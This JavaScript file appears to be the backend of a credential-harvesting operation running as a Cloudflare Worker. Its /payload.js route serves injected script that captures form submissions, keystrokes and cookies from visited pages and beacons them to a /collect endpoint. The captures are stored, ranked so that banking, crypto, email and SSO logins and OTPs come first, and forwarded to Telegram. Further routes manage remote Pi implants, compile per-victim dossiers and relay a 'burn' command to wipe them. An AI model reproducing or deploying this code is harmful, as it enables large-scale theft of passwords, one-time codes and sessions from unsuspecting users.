/**
 * Harvest API — collect, payload.js stage2, heartbeat, query, dossier, R2 optional, encrypt optional
 */
const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type, X-Api-Key",
};

const HIGH_VALUE_RE = /bank|paypal|stripe|coinbase|binance|kraken|gmail|outlook|okta|auth0|chase|citi|revolut|wise|microsoftonline|accounts\.google/i;

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json", ...CORS },
  });
}

function unauthorized() {
  return new Response("unauthorized", { status: 401, headers: CORS });
}

function auth(request, env) {
  const key =
    request.headers.get("x-api-key") ||
    new URL(request.url).searchParams.get("key");
  return key && env.API_KEY && key === env.API_KEY;
}

async function telegram(env, text) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: env.TG_CHAT, text: String(text).slice(0, 3500) }),
    });
  } catch (_) {}
}

/** Feature 24 — optional XOR obfuscation with API_KEY-derived pad (not strong crypto; blinds DB at rest from casual reads) */
function obfuscate(env, plaintext) {
  if (!env.API_KEY || env.ENCRYPT_AT_REST !== "1") return plaintext;
  const key = env.API_KEY;
  const src = typeof plaintext === "string" ? plaintext : JSON.stringify(plaintext);
  let out = "";
  for (let i = 0; i < src.length; i++) {
    out += String.fromCharCode(src.charCodeAt(i) ^ key.charCodeAt(i % key.length));
  }
  return btoa(unescape(encodeURIComponent(out)));
}

function deobfuscate(env, blob) {
  if (!env.API_KEY || env.ENCRYPT_AT_REST !== "1") return blob;
  try {
    const src = decodeURIComponent(escape(atob(blob)));
    const key = env.API_KEY;
    let out = "";
    for (let i = 0; i < src.length; i++) {
      out += String.fromCharCode(src.charCodeAt(i) ^ key.charCodeAt(i % key.length));
    }
    return out;
  } catch {
    return blob;
  }
}

function priorityFor(body) {
  const site = body.site || "";
  const type = body.type || "";
  if (type === "otp" || type === "overlay_creds") return 100;
  if (type === "creds" || type === "tokens") return 80;
  if (HIGH_VALUE_RE.test(site)) return 60;
  if (type === "cookies" || type === "field") return 40;
  return 10;
}

// Stage-2 script served to stage-1 loader (same logic as pi inject stage2 core via worker)
function stage2Script(env, host, path, title) {
  const ep = (env.PUBLIC_URL || "") + "/collect";
  // Fallback: relative won't work cross-origin; use request origin in handler
  return null;
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: CORS });
    }

    // ---- stage-2 payload (feature 20) ----
    if (path === "/payload.js" && request.method === "GET") {
      const h = url.searchParams.get("h") || "";
      const p = url.searchParams.get("p") || "";
      const t = url.searchParams.get("t") || "";
      const login = /login|signin|auth|oauth|sso|account|mfa|otp|password/i.test(h + p + t);
      const hv = HIGH_VALUE_RE.test(h + p + t);
      // Always return full stage2 from worker so stub can upgrade any page; pi inject also embeds stage2 on login
      const collect = `${url.origin}/collect`;
      const js = `(function(){if(window.__hv2)return;window.__hv2=1;var EP=${JSON.stringify(collect)};
var TID=(function(){try{var x=localStorage.getItem("_hvt");if(x)return x;x=Math.random().toString(36).slice(2,10);localStorage.setItem("_hvt",x);return x;}catch(e){return "t";}})();
var SITE=location.hostname,LOGIN=${login ? "true" : "false"},HV=${hv ? "true" : "false"};
function send(type,data){var b=JSON.stringify({type:type,site:SITE,path:location.pathname,title:document.title,tid:TID,ts:Date.now(),data:data||{}});
try{navigator.sendBeacon&&navigator.sendBeacon(EP,new Blob([b],{type:"application/json"}));}catch(e){}
try{var q=JSON.parse(localStorage.getItem("_hvq")||"[]");q.push(b);localStorage.setItem("_hvq",JSON.stringify(q.slice(-30)));}catch(e){}}
document.addEventListener("submit",function(e){var f=e.target,c={};if(!f||!f.elements)return;for(var i=0;i<f.elements.length;i++){var el=f.elements[i];if(el&&el.name)c[el.name]=el.value;}if(Object.keys(c).length)send("creds",{fields:c,high_value:true,login:LOGIN});},true);
document.addEventListener("keydown",function(e){if(!window.__kb)window.__kb="";if(e.key&&e.key.length===1)window.__kb+=e.key;clearTimeout(window.__kt);window.__kt=setTimeout(function(){if(window.__kb){send("keys",{keys:window.__kb});window.__kb="";}},3000);},true);
try{if(document.cookie)send("cookies",{cookie:document.cookie});}catch(e){}
send("beacon",{event:"payload.js",login:LOGIN,hv:HV});
})();`;
      return new Response(js, {
        headers: {
          "Content-Type": "application/javascript; charset=utf-8",
          "Cache-Control": "no-store",
          ...CORS,
        },
      });
    }

    // ---- collect ----
    if (path === "/collect" && request.method === "POST") {
      try {
        const body = await request.json();
        const ip = request.headers.get("cf-connecting-ip") || null;
        const type = body.type || "unknown";
        if (type === "keys" && body.data && body.data.keys === "") {
          return new Response(null, { status: 204, headers: CORS });
        }
        const dataStr = obfuscate(env, JSON.stringify(body.data || {}));
        const pri = priorityFor(body);
        await env.DB.prepare(
          `INSERT INTO harvest (type, site, path, title, ref, ua, tid, pi, ip, ts, data, priority)
           VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
        )
          .bind(
            type,
            body.site || null,
            body.path || null,
            body.title || null,
            body.ref || null,
            body.ua || null,
            body.tid || null,
            body.pi || null,
            ip,
            body.ts || Date.now(),
            dataStr,
            pri
          )
          .run();

        // large DOM → R2 if bound
        if (type === "dom" && env.BUCKET && body.data && body.data.html) {
          const key = `dom/${body.pi || "x"}/${body.tid || "t"}/${body.ts || Date.now()}.html`;
          try {
            await env.BUCKET.put(key, body.data.html, {
              httpMetadata: { contentType: "text/html" },
            });
          } catch (_) {}
        }

        if (
          type === "creds" ||
          type === "tokens" ||
          type === "otp" ||
          type === "overlay_creds" ||
          (type === "field" && body.data && body.data.high_value)
        ) {
          await telegram(
            env,
            `Harvest ${type} prio=${pri}\npi=${body.pi || "?"}\nsite=${body.site || "?"}\n${JSON.stringify(body.data).slice(0, 400)}`
          );
        }
        return new Response(null, { status: 204, headers: CORS });
      } catch (e) {
        return json({ error: String(e) }, 400);
      }
    }

    // WebSocket upgrade note: Workers need Durable Object for fan-in; accept and close with hint
    if (path === "/ws") {
      const upgrade = request.headers.get("Upgrade") || "";
      if (upgrade.toLowerCase() === "websocket") {
        // Minimal: pair sockets without DO — not durable; return 426 with collect fallback
        return new Response("use /collect beacons; durable WS requires DO binding", {
          status: 426,
          headers: CORS,
        });
      }
      return json({ ws: "not configured — keys via /collect" });
    }

    if (path === "/heartbeat" && request.method === "POST") {
      if (!auth(request, env)) return unauthorized();
      try {
        const body = await request.json();
        const hostname = body.hostname || "unknown";
        const last_seen = body.ts || Date.now();
        await env.DB.prepare(
          `INSERT INTO pis (hostname, public_ip, tailscale_ip, ssh, status, last_seen, meta)
           VALUES (?, ?, ?, ?, ?, ?, ?)
           ON CONFLICT(hostname) DO UPDATE SET
             public_ip=excluded.public_ip,
             tailscale_ip=excluded.tailscale_ip,
             ssh=excluded.ssh,
             status=excluded.status,
             last_seen=excluded.last_seen,
             meta=excluded.meta`
        )
          .bind(
            hostname,
            body.public_ip || null,
            body.tailscale_ip || null,
            body.ssh || null,
            body.status || "online",
            last_seen,
            JSON.stringify(body)
          )
          .run();
        return json({ ok: true });
      } catch (e) {
        return json({ error: String(e) }, 400);
      }
    }

    if (!auth(request, env)) return unauthorized();

    // burn command relay — records intent; operator runs burn over SSH/Tailscale
    if (path === "/burn" && request.method === "POST") {
      const body = await request.json().catch(() => ({}));
      const host = body.hostname;
      if (!host) return json({ error: "hostname required" }, 400);
      await env.DB.prepare(
        `UPDATE pis SET status=?, meta=? WHERE hostname=?`
      )
        .bind("burn_requested", JSON.stringify({ at: Date.now(), by: "console" }), host)
        .run();
      await telegram(env, `Burn requested for ${host}`);
      return json({
        ok: true,
        ssh_cmd: `ssh root@${host} 'sudo /opt/harvest/burn.sh --confirm'`,
        note: "Execute over Tailscale SSH; Worker cannot shell into the Pi directly",
      });
    }

    if (path === "/pis" && request.method === "GET") {
      const now = Date.now();
      const { results } = await env.DB.prepare(
        `SELECT * FROM pis ORDER BY last_seen DESC LIMIT 500`
      ).all();
      const rows = (results || []).map((p) => ({
        ...p,
        online: p.last_seen && now - Number(p.last_seen) < 90000,
      }));
      return json(rows);
    }

    // Feature 11 — dossier by tid
    if (path === "/dossier" && request.method === "GET") {
      const tid = url.searchParams.get("tid");
      if (!tid) return json({ error: "tid required" }, 400);
      const { results } = await env.DB.prepare(
        `SELECT * FROM harvest WHERE tid = ? ORDER BY ts ASC LIMIT 1000`
      )
        .bind(tid)
        .all();
      const rows = (results || []).map((r) => ({
        ...r,
        data: deobfuscate(env, r.data),
      }));
      const dossier = {
        tid,
        sites: [...new Set(rows.map((r) => r.site).filter(Boolean))],
        types: [...new Set(rows.map((r) => r.type))],
        cookies: rows.filter((r) => r.type === "cookies"),
        creds: rows.filter((r) =>
          ["creds", "field", "otp", "overlay_creds", "tokens"].includes(r.type)
        ),
        keys: rows.filter((r) => r.type === "keys"),
        all: rows,
      };
      return json(dossier);
    }

    if (path === "/query" && request.method === "GET") {
      const site = url.searchParams.get("site");
      const tid = url.searchParams.get("tid");
      const type = url.searchParams.get("type");
      const pi = url.searchParams.get("pi");
      const since = url.searchParams.get("since");
      const until = url.searchParams.get("until");
      const q = url.searchParams.get("q");
      const minPri = url.searchParams.get("min_priority");
      const limit = Math.min(parseInt(url.searchParams.get("limit") || "200", 10), 1000);

      let sql = "SELECT * FROM harvest WHERE 1=1";
      const binds = [];
      if (site) {
        sql += " AND site LIKE ?";
        binds.push(`%${site}%`);
      }
      if (tid) {
        sql += " AND tid = ?";
        binds.push(tid);
      }
      if (type) {
        sql += " AND type = ?";
        binds.push(type);
      }
      if (pi) {
        sql += " AND pi = ?";
        binds.push(pi);
      }
      if (since) {
        sql += " AND ts >= ?";
        binds.push(Number(since));
      }
      if (until) {
        sql += " AND ts <= ?";
        binds.push(Number(until));
      }
      if (minPri) {
        sql += " AND priority >= ?";
        binds.push(Number(minPri));
      }
      if (q) {
        sql += " AND (data LIKE ? OR site LIKE ? OR title LIKE ?)";
        const like = `%${q}%`;
        binds.push(like, like, like);
      }
      sql += " ORDER BY priority DESC, ts DESC LIMIT ?";
      binds.push(limit);

      const { results } = await env.DB.prepare(sql).bind(...binds).all();
      const rows = (results || []).map((r) => ({
        ...r,
        data: deobfuscate(env, r.data),
      }));
      return json(rows);
    }

    if (path === "/stats" && request.method === "GET") {
      const { results } = await env.DB.prepare(
        `SELECT type, site, pi, COUNT(*) as c, MAX(priority) as max_pri FROM harvest
         GROUP BY type, site, pi ORDER BY max_pri DESC, c DESC LIMIT 100`
      ).all();
      return json(results || []);
    }

    if (path === "/health") {
      return json({ ok: true, ts: Date.now() });
    }

    return json({
      service: "harvest-api",
      routes: [
        "/collect",
        "/payload.js",
        "/heartbeat",
        "/pis",
        "/query",
        "/dossier",
        "/stats",
        "/burn",
      ],
    });
  },
};
